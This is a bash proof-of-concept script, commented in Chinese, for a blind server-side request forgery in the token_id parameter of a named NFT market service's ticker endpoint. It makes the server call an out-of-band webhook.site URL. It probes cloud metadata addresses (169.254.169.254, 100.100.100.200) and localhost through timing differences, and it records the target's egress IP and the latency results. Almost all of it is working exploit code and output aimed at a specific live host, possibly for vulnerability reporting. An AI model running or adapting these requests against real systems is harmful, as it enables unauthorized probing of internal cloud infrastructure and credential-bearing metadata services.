#!/usr/bin/env bash
# marketronin (SLG Market Services) GET /market/ticker/nft 盲 SSRF
# 用法: ./marketronin_ticker_nft_ssrf.sh <HOST> [OOB_UUID] [OOB_HOST]
#   例: ./marketronin_ticker_nft_ssrf.sh marketronin.lastodyssey.io b606d472-b5c5-43fc-be11-2be73f03f148 webhook.site
# 注意: 本机有系统代理时必须 --noproxy '*'

set -u
HOST="${1:?usage: $0 <HOST> [OOB_UUID] [OOB_HOST]}"
UUID="${2:-}"
OOB_HOST="${3:-webhook.site}"

CURL=(curl -sS -i --noproxy '*' -m 30 -H 'User-Agent: Mozilla/5.0' -H 'signature: x')

echo "=== [0] 阴性对照：不带 token_id ==="
"${CURL[@]}" "https://${HOST}/market/ticker/nft?token=Hero"
echo

echo "=== [1] 普通 token_id（应无外发）==="
"${CURL[@]}" "https://${HOST}/market/ticker/nft?token=Hero&token_id=HERO-0001"
echo

if [ -n "$UUID" ]; then
  echo "=== [2] OOB 定性：token_id = https://${OOB_HOST}/${UUID}/marker-xyz ==="
  "${CURL[@]}" "https://${HOST}/market/ticker/nft?token=Hero&token_id=https%3A%2F%2F${OOB_HOST}%2F${UUID}%2Fmarker-xyz"
  echo
  echo "--- 去 https://${OOB_HOST}/token/${UUID}/requests 查回调："
  echo "    命中特征 url 尾部 /marker-xyz、ip=<目标云出口>、ua=python-requests/*、method=GET"
fi

echo "=== [3] 时延差分（云厂商定位 / 内网可达性） ==="
for U in \
  'http%3A%2F%2F100.100.100.200%2Flatest%2Fmeta-data%2F' \
  'http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F' \
  'http%3A%2F%2F127.0.0.1%3A80%2F' ; do
  curl -s -o /dev/null --noproxy '*' -m 60 -w "%{time_total}s  ${U}\n" \
    -H 'signature: x' "https://${HOST}/market/ticker/nft?token=Hero&token_id=${U}"
done
echo "判据: 1~5s 返回 = 建连成功；~45s/超时 = 不可达。响应体恒 500 属正常（blind）。"

# ---- 手工等价命令（单发验证） ----
# curl -H 'signature: x' \
#   'https://marketronin.lastodyssey.io/market/ticker/nft?token=Hero&token_id=https%3A%2F%2Fwebhook.site%2Fb606d472-b5c5-43fc-be11-2be73f03f148%2Fmarker-xyz'
# -> HTTP/1.1 500 {"code":500,"message":"Internal Server Error"}
#
# OOB 原始回调（webhook.site GET /token/<uuid>/requests）:
# {"data":[{"url":"https://webhook.site/<uuid>/marker-xyz","ip":"47.74.135.187",
#   "country":"Singapore","as_name":"Alibaba (US) Technology Co. Ltd.",
#   "user_agent":"python-requests/2.32.3","method":"GET"}]}
#
# 时延实测:
#   token_id=http://100.100.100.200/latest/meta-data/  -> HTTP 500, 2.46s
#   token_id=http://169.254.169.254/latest/meta-data/  -> 45s 超时
